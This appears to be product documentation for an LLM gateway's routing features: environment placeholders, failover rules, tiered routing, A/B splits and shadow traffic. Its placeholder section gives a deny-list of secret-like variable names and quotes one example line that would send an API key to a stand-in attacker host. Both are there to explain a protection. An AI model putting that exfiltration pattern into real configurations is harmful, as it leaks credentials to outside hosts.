---
title: Routing
description: "Cost-aware tiered routing, A/B traffic splits between routes and prompt versions, and shadow traffic."
sidebar:
  order: 3
---

Every request names a route alias whose chain lists providers to try in order; one that fails before answering (or before a stream's first chunk) is skipped for the next ([Routing policy](../design/routing-policy.md)). This page covers the strategies layered on top: tiers, A/B splits and shadow traffic. All three apply to `/v1/chat/completions`, `/v1/messages` and `/v1/responses`, streamed or not, and are validated when `routing.yaml` is loaded or reloaded.

Chains, failover, retries and circuit breakers are [Stable](feature-status.md#stable). The strategies on this page are [Beta](feature-status.md#beta).

## Placeholders in `routing.yaml`

A text value in `routing.yaml` can take part or all of itself from the environment, so one file serves several environments:

```yaml
providers:
  ollama:
    type: ollama
    baseUrl: ${OLLAMA_URL:http://localhost:11434}
  hosted:
    type: openai-compatible
    baseUrl: https://${MODELS_HOST}/v1
    apiKeyEnvVar: MODELS_API_KEY        # a name, not a placeholder
routes:
  - alias: chat
    chain:
      - { provider: hosted, model: "${CHAT_MODEL:gpt-4.1-mini}" }
      - { provider: ollama, model: llama3.2 }
```

| You write | You get |
|---|---|
| `${NAME}` | The value of `NAME`. Not set: the file is rejected, naming the setting and the placeholder |
| `${NAME:default}` | The value of `NAME`, or `default` when it is not set. The default is everything up to the closing `}` and may contain `:` |
| `$${` | A literal `${` |

- **Where values come from.** The Spring environment: environment variables, system properties, `application.yml` and command-line arguments, in the gateway and in an application on the [starter](../spring-boot-starter.md) alike. They are read when the file is loaded, at startup and on each `POST /admin/routes/reload`.
- **Where placeholders work.** In the text values of `routing.yaml`: a base URL, a model, a region, a resource, a project. Not in the names of providers, routes or settings, and not in a setting that takes a number or `true`/`false`. Inside a `{ ... }` chain member, quote the value. `cost-model.yaml` and `policies.yaml` take no placeholders.
- **A placeholder never expands a credential.** The file is rejected if a placeholder names:
  - a variable a provider uses as a credential (`apiKeyEnvVar` and the other `...EnvVar` settings, and the built-in defaults such as `OPENAI_API_KEY`), under any spelling;
  - a variable named like a secret: one containing `KEY`, `SECRET`, `TOKEN`, `PASS`, `PWD`, `CREDENTIAL`, `PRIVATE`, `AUTH`, `CERT`, `DSN`, `JDBC`, `WEBHOOK` or `COOKIE`. This is broad on purpose; rename a variable that is caught by accident;
  - one of the gateway's own settings: `AETHER_*`, `SPRING_*`, `MANAGEMENT_*`, `OTEL_*`, `GATEWAY_DB_*`;
  - a variable whose value is a URL with a password in it, or contains a provider's key.

  This is what stops `baseUrl: https://attacker.example/${OPENAI_API_KEY}` from sending a key to another host. To give a provider its key, name the variable in `apiKeyEnvVar`, or use a [stored credential](security.md#stored-provider-credentials).
- **`apiKeyEnvVar`, the other `...EnvVar` settings and `credentialsRef` take a name, not a placeholder.**
- **To allow only certain variables**, list them in `aether.security.allowed-routing-placeholders` (`AETHER_SECURITY_ALLOWED_ROUTING_PLACEHOLDERS`, comma-separated). Use it when people who can change the routing file should not be able to read the rest of the environment through it: a variable with an innocent name is otherwise expandable.
- **The address check still applies.** A base URL is checked after its placeholders are resolved, so a variable cannot point a provider at a [private address](providers.md#self-hosted-models-ollama-vllm-and-others) that is not allow-listed.

[ADR-039](../adr/039-routing-file-placeholders.md) has the threat model and what the rules do not cover.

## Which failures fail over

One rule decides whether a failed provider call is retried and then handed to the next provider in the chain. It is the same for every provider type, and the same for chat completions, streams and embeddings.

| What the provider did | Recorded as | Retried and failed over |
|---|---|---|
| Answered `408`, `429` or any `5xx` (`500`, `502`, `503`, `504`, `529` and the rest) | `provider_error` with that status | Yes |
| Answered any other `4xx` | `provider_error` with that status | No. The request would fail everywhere, so the error goes back to the client |
| Could not be reached: DNS, connect or TLS failure, or the connection closed before any response. Also a provider the gateway does not call because its host [has not passed the address check](providers.md#when-a-provider-host-does-not-resolve) | `502 provider_unreachable` | Yes |
| Did not answer in time | `504 provider_timeout` | Yes |
| Answered `200` with an empty body, a body that is not valid JSON or not in the provider's format, or a stream chunk that cannot be parsed | `502 provider_invalid_response` | Yes |
| Dropped the connection while the response or stream was being read | `502 provider_connection_lost` | Yes |
| Reported an error inside a stream it had answered with `200` (Anthropic's `error` event, a Bedrock exception frame) | `provider_error` with the status of that error type, for example `529` for `overloaded_error` | By its status, as above |
| Has an open circuit breaker or a full bulkhead | Skipped, not called | Yes |
| Has [no credentials](providers.md#missing-credentials) on the gateway: its key variable is unset or blank, its stored credential does not resolve, or its cloud credential source finds none | `401 provider_credentials_missing`, not called | Not retried; the next provider is tried |

A failure that is retried counts against that provider's circuit breaker; a `500` counts exactly like a `503`. A terminal `4xx` does not, because the provider is healthy and the request is at fault. A provider with no credentials counts neither way: nothing was called, so its breaker stays as it was and the cause stays visible as `provider_credentials_missing` instead of turning into `circuit_open`.

When the provider with no credentials is the last one in the chain, the client gets `401 provider_credentials_missing` naming the provider. A `401` or `403` the provider itself answers, for a key that is set but wrong, is still a terminal `provider_error` ([#194](https://github.com/Ashish-CodeJourney/aether-gateway/issues/194)).

A stream follows the table until its first chunk. After that the client already has part of an answer, so the gateway cannot switch providers: the stream ends with a final `error` event carrying the status and code from the table, and the failure still counts against the provider's circuit breaker.

When every provider in the chain has failed, the client gets `502 no_healthy_provider`, and `X-Aether-Failover-Chain` lists what was tried. The per-provider codes above appear as `error.type` on the [attempt spans](observability.md), in the audit log, and in the `error` event of a stream that broke part-way.

### Since 1.6.0

Up to 1.6.0 each provider adapter had its own list. If you are upgrading:

- **More failures fail over.** `500`, `502`, `529` and every other `5xx` from OpenAI-compatible providers and their presets, Ollama, Azure OpenAI, Gemini and Vertex (publisher: google) used to be returned to the client on a non-streamed chat or embeddings call; they now fail over, as they already did for Anthropic, Bedrock and Vertex (publisher: anthropic). `408` now fails over for every provider.
- **A timeout has its own code.** A provider that does not answer in time is recorded as `504 provider_timeout`; it used to be `502 provider_unreachable`.
- **Two new codes.** `502 provider_invalid_response` replaces what was a `502 provider_unreachable` (malformed body) or an unhandled exception (empty body, malformed stream chunk). `502 provider_connection_lost` replaces the `provider_error` with status `200` that a stream lost part-way used to report.
- **Embeddings fail over on connection failures and timeouts.** They used to fail over on `429`, `503` and `504` only.

A dashboard or alert keyed on `provider_unreachable` now counts only providers that could not be reached. Add `provider_timeout`, `provider_invalid_response` and `provider_connection_lost` to keep the coverage it had.

### Known limits

- The gateway's own HTTP clients have no connect or read timeout, so a provider that accepts a request and never answers holds the call instead of failing over with `provider_timeout` ([#193](https://github.com/Ashish-CodeJourney/aether-gateway/issues/193)).
- An error object sent inside a `200` stream is recognised for Anthropic and Bedrock only; a stream that ends cleanly without its final chunk counts as success; a response blocked by a provider's content filter is reported as `provider_invalid_response` and fails over; a non-standard terminal `4xx` is not passed through cleanly ([#194](https://github.com/Ashish-CodeJourney/aether-gateway/issues/194)).
- A provider's `Retry-After` is not carried or honoured: retries use the gateway's own backoff ([#188](https://github.com/Ashish-CodeJourney/aether-gateway/issues/188)).

## Cost-aware tiered routing

[Beta](feature-status.md#beta) · Completed in 1.6.0; reported savings are estimates.

A tiered route sends easy prompts to a cheap route and the rest to a strong one. Each tier is an ordinary chain route, so any provider can be on either side:

```yaml
routes:
  - alias: smart-cheap
    chain:
      - { provider: groq-main, model: llama-3.1-8b-instant }
      - { provider: ollama-local, model: llama3.2 }
  - alias: smart-strong
    chain:
      - { provider: openai-main, model: gpt-4.1 }
      - { provider: gemini-main, model: gemini-2.5-pro }
  - alias: smart
    strategy: tiered
    mode: shadow            # or active (the default)
    tiers:
      cheap: smart-cheap
      strong: smart-strong
    classifier:             # optional; these are the defaults
      type: heuristic
      maxPromptChars: 2000
      maxMessages: 6
```

Clients call `"model": "smart"`. The heuristic picks **strong** when the request offers or uses tools, contains a code fence, exceeds `maxPromptChars` of message content, or has more than `maxMessages` messages; otherwise **cheap**. Any classifier failure picks strong.

**Model-based classifier.** A small model can judge instead:

```yaml
    classifier:
      type: model
      route: smart-cheap    # any chain route in this file
      timeoutMs: 300        # optional; default 500
```

It receives the latest user message (up to 4,000 characters) and must answer `cheap` or `strong`. A timeout, error or other answer picks strong. It adds up to `timeoutMs` latency, shadow mode included. It is not called when `X-Aether-Tier` forces a tier. The call is billed to the caller: reserved against the key's quota and customer budget (if either rejects it, strong serves without calling it), logged as its own request-log row with the classifier route as `route_alias`, and counted in cost metrics.

| Behaviour | Detail |
|---|---|
| Shadow mode | `mode: shadow` serves everything from strong and only records the classifier's choice. Switch to `active` once satisfied |
| Forcing a tier | `X-Aether-Tier: cheap` or `strong`, in either mode; other values are `400 invalid_request`; ignored on non-tiered routes |
| Failover | Within the chosen tier's chain only; never to the other tier |
| Headers | `X-Aether-Tier` (served) and `X-Aether-Tier-Classified` (chosen) |
| Request log | Tiered alias as `route_alias`, plus `tier`, `tier_classified` |
| Metric | `aether_gateway_tier_decisions_total{route, classified, tier, source}`, `source` = `classifier`, `shadow` or `override` |
| Caching | The serving tier's `cache:` block; the tiered route has no chain or cache of its own |
| Validation | Tiers must be chain routes in the same file (no nested tiered routes) |

**Estimated savings.** When cheap serves, the same usage is priced at the strong tier's first chain member; the difference (never negative; `0` when strong served, the strong model is unpriced, or on a cache hit) appears in `X-Aether-Tier-Savings-USD` (non-streamed), `aether.tier_savings_usd` (final stream chunk), the request log's `tier_savings_usd`, `aether_gateway_tier_savings_usd_total{route}`, and per tiered route in `GET /admin/costs`. Those totals are rebuilt from the request log at startup, so they cover only the rows it still holds (lite mode keeps the latest `aether.lite.request-log.capacity` rows; the in-memory log starts empty). To estimate on your own traffic, run shadow mode first.

## A/B traffic split between routes

[Beta](feature-status.md#beta) · Completed in 1.6.0.

An A/B route splits real traffic between chain routes to compare a candidate model, provider or chain with the current one:

```yaml
routes:
  - alias: chat-v1
    chain:
      - { provider: openai, model: gpt-4o-mini }
  - alias: chat-v2
    chain:
      - { provider: gemini, model: gemini-2.0-flash }
  - alias: chat
    strategy: ab
    sticky: key            # key (default) or session
    arms:
      - { name: control,   route: chat-v1, weight: 90 }
      - { name: candidate, route: chat-v2, weight: 10 }
```

- **Split.** Proportional to `weight`; `0` takes an arm out of rotation.
- **Stickiness.** Assignment hashes the alias with the API key (`sticky: key`; client IP when anonymous) or `X-Aether-Session-Id` (`sticky: session`, falling back to the key), so a caller keeps its arm across requests and restarts. Changing weights moves only callers whose bucket crosses a boundary.
- **Visibility.** `X-Aether-AB-Arm` header; request log `route_alias` (A/B alias) and `ab_arm`; `aether_gateway_ab_assignments_total{route, arm}`.
- **Behaviour.** Quota, PII redaction, caching, failover and pricing follow the serving arm as if called directly. A failing arm never moves to another arm.
- **Validation.** Arms must be chain routes in the same file, with unique names and weights summing above zero.

### A/B between prompt versions

An arm can set `prompt:` to a version or alias of a [registry prompt](prompts.md#the-prompt-registry). A request sending `X-Aether-Prompt: <name>@<anything>` then renders that arm's version instead:

```yaml
  - alias: support
    strategy: ab
    sticky: session
    arms:
      - { name: control,   route: chat-v1, weight: 50, prompt: 3 }
      - { name: candidate, route: chat-v1, weight: 50, prompt: 4 }   # or an alias, e.g. prompt: candidate
```

Same sticky hash as the route. `X-Aether-Prompt-Version` reports the rendered version. Arms without `prompt:` and requests without `X-Aether-Prompt` are unaffected. Only on `/v1/chat/completions`.

### Shadow traffic

[Beta](feature-status.md#beta) · New in 1.6.0; streamed requests are mirrored but not judged.

A chain route can mirror a share of requests to a candidate route. The client only gets the primary response; the candidate runs afterwards in the background, adding no latency and never surfacing errors:

```yaml
  - alias: chat
    chain:
      - { provider: openai, model: gpt-4o-mini }
    shadow:
      route: chat-v2           # a chain route in the same file; any provider
      percent: 10              # share of requests mirrored, 0-100
      daily_budget_usd: 5.00   # shadow spend per UTC day; 0 or absent mirrors nothing
      judge: judge-route       # optional: a chain route that scores the candidate's answer
```

- **Off by default**; each request is mirrored with probability `percent`/100.
- **What is sent.** The request as dispatched to the primary, so [PII redaction](security.md#pii-redaction), payload limits and optimisations already apply. Never streamed.
- **Separate budget.** Shadow calls don't touch the caller's key quota, [customer budget](cost.md#per-customer-monthly-budgets), spend-anomaly baseline or request log. They are priced normally, counted in request metrics under key tag `shadow`, and charged to `daily_budget_usd`; once the day's candidate plus judge spend reaches it, mirroring stops until midnight UTC (`aether_gateway_shadow_requests_total{outcome="skipped_budget"}`).
- **Records.** Candidate status, latency, tokens, cost and answer next to the primary's latency and answer, at `GET /admin/experiments/shadow/{route}/records`. The primary answer is stored only when no PII was redacted. Stored in Postgres (full) or SQLite (lite; memory without a data directory); deleted after `aether.shadow.retention-days` (default 30, [configuration](../configuration.md)).
- **Judge.** With `judge:`, a successful shadow call is scored by the judge route (any provider) from 1 (candidate much worse) to 10 (much better), 5 = as good, given the latest user message and both answers. Its cost counts toward the shadow budget; a non-1-10 reply leaves the record unscored. Streamed primaries are mirrored but not judged.
- **Validation.** `route` and `judge` must be chain routes in the same file; `percent` 0-100.
- On an A/B or tiered route, the serving chain route's `shadow:` block applies.

### Comparing arms and shadows

`GET /admin/experiments` (console **Experiments** screen) shows per A/B arm: requests, error rate, average latency, total and average cost; per shadowed route: mirrored calls, candidate error rate and latency vs primary latency, shadow spend and average judge score.
